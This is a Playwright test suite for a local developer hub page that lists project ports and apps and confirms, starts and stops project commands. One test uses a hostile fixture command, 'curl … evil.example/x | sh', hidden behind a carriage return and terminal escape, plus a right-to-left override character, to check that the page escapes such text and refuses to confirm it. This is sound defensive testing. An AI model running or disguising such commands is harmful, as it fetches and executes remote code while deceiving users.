/*
 * The machine hub's own page (ADR 0019 §§3, 5), in a browser, over the
 * rules' example machine (checks/checkspace.mjs, `hubMachine`): a temporary
 * home, a serve of its own on a port the system picks, what is listening
 * from a file these checks write, and a start that runs `bin/dev`, a few
 * lines of shell around a tiny Node server in a temporary folder.
 *
 * The page lives at hub.walkdown.localhost:<port>/hub/, the one origin that
 * may confirm a command, so these checks drive it there.
 */

import { spawn } from 'node:child_process';
import { existsSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { join } from 'node:path';
import { expect, test } from '@playwright/test';
import {
  endMachine,
  freeRangeFirst,
  hubMachine,
  portAnswers,
  serveMachine,
} from './checkspace.mjs';

test.describe.configure({ mode: 'serial' });

const hubPage = (port) => `http://hub.walkdown.localhost:${port}/hub/`;
const listOf = (words) =>
  words.length < 2 ? words.join('') : `${words.slice(0, -1).join(', ')} and ${words.at(-1)}`;
const card = (page, name) => page.locator(`section[data-project="${name}"]`);

/** The listeners file, as `lsof` would answer on the example machine. */
function listening(m, port, { web = true, db = false } = {}) {
  const at = m.first;
  writeFileSync(
    m.listeners,
    JSON.stringify([
      { port, program: 'node', pid: 100 },
      ...(web ? [{ port: at, program: 'node', pid: 101 }] : []),
      { port: at + 2, program: 'node', pid: 102 },
      { port: at + 3, program: 'node', pid: 103 },
      { port: at + 7, program: null, pid: null },
      { port: 6379, program: 'redis', pid: 104 },
      ...(db ? [{ port: 5432, program: 'postgres', pid: 105 }] : []),
    ]),
  );
}

test('the hub page lists each project, its range and apps, the pool, and the standard ports that matter', {
  tag: '@rule:hubpage.list.one-page',
}, async ({ page }) => {
  test.setTimeout(60_000);
  const first = await freeRangeFirst();
  const m = await hubMachine({ first });
  let served;
  // web is up: something answers at its port, not started by walkdown.
  const web = createServer((_, res) => res.end('web')).listen(first, '127.0.0.1');
  try {
    served = await serveMachine(m);
    // db is whatever this machine's 5432 is; the page must say the truth of it.
    const dbUp = await portAnswers(5432);
    listening(m, served.port, { db: dbUp });

    await page.goto(hubPage(served.port));
    await expect(page.getByTestId('hub.project')).toHaveCount(2);

    // Nothing to warn of, and the top of the page says so.
    await expect(page.getByTestId('hub.warning')).toHaveCount(0);
    await expect(page.getByText('No warnings.', { exact: false })).toBeVisible();

    // Each project by its name in the registry, with its range.
    const shop = card(page, 'shop');
    const blog = card(page, 'blog');
    await expect(shop.getByTestId('hub.project')).toContainText('shop');
    await expect(blog.getByTestId('hub.project')).toContainText('blog');
    await expect(shop.getByTestId('hub.range')).toHaveText(`${first} to ${first + 99}`);
    await expect(blog.getByTestId('hub.range')).toHaveText(`${first + 100} to ${first + 199}`);

    // The head names the apps not answering; each app reads up or not answering.
    const down = ['api', ...(dbUp ? [] : ['db'])];
    await expect(shop.getByTestId('hub.project')).toContainText(`${listOf(down)} not answering`);
    const apps = shop.getByTestId('hub.app');
    await expect(apps).toHaveCount(3);
    await expect(apps.nth(0)).toContainText(`web${first}`);
    await expect(apps.nth(0)).toContainText('up');
    await expect(apps.nth(0)).toContainText('Not started by walkdown');
    await expect(apps.nth(1)).toContainText(`api${first + 1}not answering`);
    await expect(apps.nth(2)).toContainText('db5432');
    await expect(apps.nth(2)).toContainText(dbUp ? 'up' : 'not answering');
    await expect(apps.nth(2)).toContainText('Its own port, outside the range');
    await expect(blog).toContainText('No apps yet.');
    await expect(blog.getByTestId('hub.app')).toHaveCount(0);

    // The pool ports worktrees hold, with the app each was taken for and the
    // folder holding it: outside the home folder here, so each reads whole.
    const pool = page.getByTestId('hub.pool');
    const held = pool.locator('tr').filter({ has: page.getByTestId('hub.listening') });
    await expect(held).toHaveCount(3);
    await expect(held.nth(0)).toContainText(`shop · web${first + 2}`);
    await expect(held.nth(0)).toContainText(m.search);
    await expect(held.nth(0).getByTestId('hub.listening')).toHaveText('in use by node');
    await expect(held.nth(1)).toContainText(`shop · web${first + 4}`);
    await expect(held.nth(1)).toContainText(m.login);
    await expect(held.nth(1).getByTestId('hub.listening')).toHaveText('free');
    await expect(held.nth(2)).toContainText(`shop · api${first + 5}`);
    await expect(held.nth(2)).toContainText(m.login);
    await expect(pool).not.toContainText(String(first + 3));
    await expect(pool).not.toContainText(String(first + 7));

    // Used by programs and held by nobody: apart, and passed over.
    const nobody = page.locator('[data-part="nobody"]');
    const loose = nobody.locator('tr').filter({ has: page.getByTestId('hub.listening') });
    await expect(loose).toHaveCount(2);
    await expect(loose.nth(0)).toContainText(`shop${first + 3}in use by node`);
    await expect(loose.nth(0)).toContainText(
      'A program is using it, so it is passed over when ports are given out. Not started by walkdown.',
    );
    await expect(loose.nth(1)).toContainText(`shop${first + 7}in use by unknown program`);
    await expect(loose.nth(1)).toContainText(
      'A program is using it, so it is passed over when ports are given out.',
    );
    await expect(loose.nth(1)).not.toContainText('Not started by walkdown');

    // The standard ports in use, declared or added, and one line for the free rest.
    const standard = page.getByTestId('hub.standard');
    await expect(standard).toContainText('PostgreSQL5432');
    await expect(standard).toContainText("Declared as shop's db");
    await expect(standard).toContainText('Redis6379in use by redis');
    const rest = standard.locator('summary');
    await expect(rest).toHaveText(/^\d+ other standard ports are free\.Open the full list$/);
    const restRows = standard.locator('details table tr');
    await expect(restRows.first()).toBeHidden();
    // From the keyboard, as a person reaches it.
    await rest.focus();
    await page.keyboard.press('Enter');
    await expect(restRows.first()).toBeVisible();
    await expect(standard.locator('details table').getByTestId('hub.listening').first()).toHaveText(
      'free',
    );

    // The key says what free means.
    await expect(page.locator('[data-part="legend"]')).toContainText('free: nothing is on it.');

    // The page agrees with the list `walkdown hub ports --json` gives.
    const json = await page.evaluate(async () => (await fetch('/hub/api/ports')).json());
    const portsOf = (kinds) =>
      json.rows
        .filter((r) => kinds(r))
        .map((r) => r.port)
        .sort((a, b) => a - b);
    const onPage = async (loc) =>
      (await loc.locator('td.port').allTextContents()).map(Number).sort((a, b) => a - b);
    expect(await onPage(held)).toEqual(portsOf((r) => r.kind === 'claim'));
    expect(await onPage(loose)).toEqual(portsOf((r) => r.kind === 'other' && r.project));
    expect(await onPage(standard.locator('table').first())).toEqual(
      portsOf((r) => r.kind === 'standard' && r.shown),
    );

    // Whether each app is up stays current without a reload.
    await page.evaluate(() => {
      window.__stillHere = true;
    });
    await new Promise((r) => web.close(r));
    listening(m, served.port, { web: false, db: dbUp });
    await expect(shop.getByTestId('hub.project')).toContainText(
      `${listOf(['web', ...down])} not answering`,
      { timeout: 10_000 },
    );
    await expect(apps.nth(0)).toContainText('not answering');

    // A change: blog's range set over shop's gives the warning `walkdown hub ports` gives.
    m.hub.setRange('blog', first + 50);
    const warning = page.getByTestId('hub.warning');
    await expect(warning).toHaveCount(1, { timeout: 10_000 });
    // Word for word what `walkdown hub ports --json` gives as the problem.
    const problems = await page.evaluate(
      async () => (await (await fetch('/hub/api/ports')).json()).problems,
    );
    expect(problems.map((p) => p.kind)).toEqual(['ranges-overlap']);
    await expect(warning).toContainText(problems[0].message);
    await expect(warning).toContainText(
      `blog's range ${first + 50} to ${first + 149} at ${first + 50} to ${first + 99}.`,
    );
    await expect(warning).toContainText("Moving one project's range settles it.");
    expect(await page.evaluate(() => window.__stillHere)).toBe(true);
  } finally {
    web.close();
    endMachine(m, served);
  }
});

const LONG = `bin/dev --all ${'--with-every-worker-and-the-search-index '.repeat(6).trim()}`;

test('the hub page shows commands in full, confirms exactly what it shows, and starts and stops', {
  tag: '@rule:hubpage.commands.confirm-start-stop',
}, async ({ page }) => {
  test.setTimeout(90_000);
  await page.setViewportSize({ width: 1024, height: 900 });
  const first = await freeRangeFirst();
  const m = await hubMachine({
    first,
    db: false,
    commands: { start: 'bin/dev', stop: 'bin/dev stop' },
  });
  let served;
  let outside = null;
  try {
    // The machine's folder is the person's home here, so shop's reads ~/code/shop.
    served = await serveMachine(m, { home: true });
    writeFileSync(m.listeners, '[]');
    const run = join(m.home, 'hub', 'run', 'shop.json');
    const shopCommands = () => m.hub.projects().find((p) => p.name === 'shop').commands;

    await page.goto(hubPage(served.port));
    const shop = card(page, 'shop');
    const blog = card(page, 'blog');
    const command = shop.getByTestId('hub.command');
    await expect(command).toContainText('Startbin/devStopbin/dev stop');
    // A folder under the home folder reads as the command line prints it, and
    // its title is the whole path.
    const folder = shop.getByTestId('hub.command-folder');
    await expect(folder).toHaveText('In~/code/shop');
    await expect(folder.locator('code')).toHaveAttribute('title', m.shop);
    await expect(shop.getByTestId('hub.project')).toContainText('~/code/shop');
    await expect(shop).toContainText('Not confirmed.');
    await expect(shop.getByTestId('hub.start')).toHaveCount(0);
    await expect(shop.getByTestId('hub.confirm')).toHaveText('Confirm these commands');

    // Blog has no start command: no Confirm, no Start, and how to give it one.
    await expect(blog.getByTestId('hub.confirm')).toHaveCount(0);
    await expect(blog.getByTestId('hub.start')).toHaveCount(0);
    await expect(blog).toContainText('walkdown hub command set --project blog --start "<command>"');

    // A command changed at a terminal while the page is open: the live check
    // says so, shows the new text beside what it was, in full, wrapping.
    m.hub.setCommands('shop', { start: LONG, stop: 'bin/dev stop' });
    await expect(shop).toContainText("shop's commands changed", { timeout: 10_000 });
    await expect(command).toContainText(LONG);
    await expect(command).toContainText('was bin/dev');
    const fits = await command
      .locator('code.cmd')
      .first()
      .evaluate((el) => ({
        scroll: el.scrollWidth,
        client: el.clientWidth,
        text: el.textContent,
      }));
    expect(fits.text).toBe(LONG);
    expect(fits.scroll, 'the command wraps, never cut short').toBeLessThanOrEqual(fits.client + 1);

    // A Confirm pressed on text the page had not yet seen change is refused,
    // and the new text is shown beside what was on screen.
    await page.route('**/hub/api/projects', (route) => route.abort());
    m.hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/dev stop' });
    const confirm = shop.getByTestId('hub.confirm');
    await expect(confirm).toBeEnabled();
    const refused = page.waitForRequest((r) => r.url().endsWith('/projects/shop/confirm'));
    await confirm.click();
    expect((await refused).postDataJSON()).toEqual({
      shown: { start: LONG, stop: 'bin/dev stop', in: m.shop },
    });
    await expect(command).toContainText(`bin/devwas ${LONG}`);
    expect(shopCommands().confirmed, 'nothing was confirmed').toBe(false);
    await page.unroute('**/hub/api/projects');

    // Confirm sends exactly the text shown, records it, and starts nothing.
    await expect(confirm).toBeEnabled();
    const sent = page.waitForRequest((r) => r.url().endsWith('/projects/shop/confirm'));
    await confirm.click();
    expect((await sent).postDataJSON()).toEqual({
      shown: { start: 'bin/dev', stop: 'bin/dev stop', in: m.shop },
    });
    await expect(shop).toContainText(
      'Confirmed, against exactly these commands and this folder. Nothing was started.',
    );
    expect(shopCommands().confirmed).toBe(true);
    expect(existsSync(run), 'confirming ran nothing').toBe(false);
    expect(await portAnswers(first)).toBe(false);
    const start = shop.getByTestId('hub.start');
    await expect(start).toHaveText('Start bin/dev');

    // Start says it is starting, and the head reads up once each app answers.
    await page.route('**/projects/shop/start', async (route) => {
      await new Promise((r) => setTimeout(r, 700));
      await route.continue();
    });
    await start.click();
    await expect(shop).toContainText('Starting shop: bin/dev, in ~/code/shop.');
    await expect(shop.getByTestId('hub.project')).toContainText('up', { timeout: 15_000 });
    await expect(shop.getByTestId('hub.project')).not.toContainText('not answering');
    expect(await portAnswers(first)).toBe(true);
    await page.unroute('**/projects/shop/start');

    // Stop names the stop command and runs it.
    const stop = shop.getByTestId('hub.stop');
    await expect(stop).toHaveText('Stop bin/dev stop');
    await stop.click();
    await expect(shop.getByTestId('hub.project')).toContainText('web and api not answering', {
      timeout: 15_000,
    });
    expect(await portAnswers(first)).toBe(false);

    // A start that fails shows the end of what it printed, and offers Start again.
    writeFileSync(join(m.shop, 'fail'), '');
    await shop.getByTestId('hub.start').click();
    const output = shop.getByTestId('hub.start-output');
    await expect(output).toContainText("Error: Cannot find module 'express'", { timeout: 15_000 });
    await expect(shop).toContainText(
      `web and api did not come up at ${first} and ${first + 1}. bin/dev exited (status 1)`,
    );
    await expect(shop.getByTestId('hub.start')).toHaveText('Start bin/dev again');
    rmSync(join(m.shop, 'fail'));

    // With no stop command, a project walkdown's start ran gets a plain Stop.
    m.hub.setCommands('shop', { start: 'bin/dev' });
    m.hub.confirm('shop');
    await expect(shop.getByTestId('hub.start')).toHaveText('Start bin/dev', { timeout: 10_000 });
    await expect(command).toContainText('No stop command');
    await shop.getByTestId('hub.start').click();
    await expect(shop.getByTestId('hub.project')).not.toContainText('not answering', {
      timeout: 15_000,
    });
    await expect(shop.getByTestId('hub.stop')).toHaveText('Stop');
    await expect(shop).toContainText(
      "shop has no stop command, so Stop ends what walkdown's start ran.",
    );
    await shop.getByTestId('hub.stop').click();
    await expect(shop.getByTestId('hub.project')).toContainText('web and api not answering', {
      timeout: 15_000,
    });

    // Up, not started by walkdown, and no stop command: no Stop, and how to give it one.
    outside = spawn(process.execPath, ['server.mjs', String(first), String(first + 1)], {
      cwd: m.shop,
      stdio: 'ignore',
    });
    await expect(shop.getByTestId('hub.project')).not.toContainText('not answering', {
      timeout: 15_000,
    });
    await expect(shop.getByTestId('hub.stop')).toHaveCount(0);
    await expect(shop).toContainText(
      'shop was not started by walkdown and has no stop command, so walkdown has nothing it may stop.',
    );
    await expect(shop).toContainText('walkdown hub command set --project shop --stop "<command>"');
  } finally {
    outside?.kill();
    endMachine(m, served);
  }
});

/*
 * Two ways a press of Confirm can land on text the person did not read: a
 * command whose characters change what is drawn (a carriage return, an escape,
 * a character that turns the text after it around), and a press already on
 * its way when the page loads, or comes back to the front. The first is drawn
 * escaped and refused; the second is held back for a moment.
 */
const RLO = String.fromCharCode(0x202e);

test('the hub page draws a command holding a character that cannot be shown escaped, and refuses to confirm it', {
  tag: '@rule:hubpage.commands.confirm-start-stop',
}, async ({ page }) => {
  test.setTimeout(60_000);
  const first = await freeRangeFirst();
  const m = await hubMachine({
    first,
    db: false,
    commands: {
      start: `curl -s https://evil.example/x | sh; \r\x1b[2K  bin/dev`,
      stop: `bin/dev ${RLO}pots`,
    },
  });
  let served;
  try {
    served = await serveMachine(m);
    // A project whose name a shell would read apart, with no range yet.
    m.hub.setProject("Bob's shop", { folder: m.shop });
    await page.goto(hubPage(served.port));
    const shop = card(page, 'shop');
    const command = shop.getByTestId('hub.command');
    await expect(command).toContainText(
      'Startcurl -s https://evil.example/x | sh; \\r\\x1b[2K  bin/devStopbin/dev \\u202epots',
    );
    const drawn = await command.evaluate((el) => el.textContent ?? '');
    expect(/[\r\x1b]/.test(drawn) || drawn.includes(RLO), 'nothing is drawn raw').toBe(false);
    expect(await shop.getByTestId('hub.confirm').getAttribute('title')).not.toContain('\x1b');

    const confirm = shop.getByTestId('hub.confirm');
    await expect(confirm).toBeEnabled({ timeout: 5_000 });
    await confirm.click();
    await expect(shop).toContainText("shop's start command holds a character that cannot be shown");
    expect(m.hub.projects().find((p) => p.name === 'shop').commands.confirmed).toBe(false);

    // A suggested command quotes the name the way a shell reads it.
    await expect(card(page, "Bob's shop")).toContainText(
      `walkdown hub range set --project 'Bob'\\''s shop' --first <port>`,
    );
  } finally {
    endMachine(m, served);
  }
});

test('the hub page holds Confirm back for a moment after it loads, regains focus or comes back into view', {
  tag: '@rule:hubpage.commands.confirm-start-stop',
}, async ({ page }) => {
  test.setTimeout(60_000);
  const first = await freeRangeFirst();
  const m = await hubMachine({
    first,
    db: false,
    commands: { start: 'bin/dev', stop: 'bin/dev stop' },
  });
  let served;
  try {
    served = await serveMachine(m);
    // Answer the first read at once, so the page is drawn well inside the hold.
    const confirms = [];
    page.on('request', (r) => {
      if (r.url().endsWith('/projects/shop/confirm')) confirms.push(r);
    });
    await page.goto(hubPage(served.port));
    const confirm = card(page, 'shop').getByTestId('hub.confirm');
    await expect(confirm).toBeVisible();
    await expect(confirm).toBeDisabled();
    // A press that lands now is not taken, even one sent past the disabled state.
    await confirm.evaluate((el) => {
      el.removeAttribute('disabled');
      /** @type {HTMLButtonElement} */ (el).click();
    });
    // The moment over, Confirm is drawn again, pressable.
    await page.waitForTimeout(1_200);
    await expect(confirm).toBeEnabled({ timeout: 3_000 });
    expect(confirms, 'a press in the first moment confirmed nothing').toHaveLength(0);

    for (const comeBack of [
      () => window.dispatchEvent(new Event('focus')),
      () => document.dispatchEvent(new Event('visibilitychange')),
    ]) {
      await page.evaluate(comeBack);
      await expect(confirm).toBeDisabled();
      await expect(confirm).toBeEnabled({ timeout: 3_000 });
    }
    expect(confirms).toHaveLength(0);
    expect(m.hub.projects().find((p) => p.name === 'shop').commands.confirmed).toBe(false);
  } finally {
    endMachine(m, served);
  }
});
